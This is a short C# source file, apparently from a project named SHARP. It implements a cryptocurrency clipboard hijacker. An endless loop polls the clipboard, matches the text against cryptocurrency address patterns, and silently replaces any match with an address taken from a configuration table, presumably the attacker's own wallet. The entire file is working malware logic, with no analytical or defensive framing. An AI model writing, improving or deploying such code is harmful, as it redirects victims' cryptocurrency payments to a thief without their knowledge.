using System;
using System.Collections.Generic;
using System.Text.RegularExpressions;

namespace SHARP
{
    internal class Monitor
    {
        // Previous clipboard content
        private static string previous_buffer = "";

        // Clipboard is changed
        private static bool clipboard_changed(string buffer)
        {
            if (buffer != previous_buffer)
            {
                previous_buffer = buffer;
                return true;
            }
            return false;
        }

        // Find & Replace crypto addresses in clipboard
        private static void replace_clipboard(string buffer)
        {
            if (string.IsNullOrEmpty(buffer))
                return;
            foreach (KeyValuePair<string, Regex> dictonary in Patterns.patterns)
            {
                string cryptocurrency = dictonary.Key;
                Regex pattern = dictonary.Value;
                if (pattern.Match(buffer).Success)
                {
                    string replace_to = Config.addresses[cryptocurrency];
                    if (!string.IsNullOrEmpty(replace_to) && !buffer.Equals(replace_to))
                    {
                        Clipboard.SetText(replace_to);
                        return;
                    }
                }
            }
        }

        // Run loop
        public static void run()
        {
            while (true)
            {
                string buffer = Clipboard.GetText();
                if (clipboard_changed(buffer))
                    replace_clipboard(buffer);
                System.Threading.Thread.Sleep(Config.clipboard_check_delay);
            }
        }
    }
}
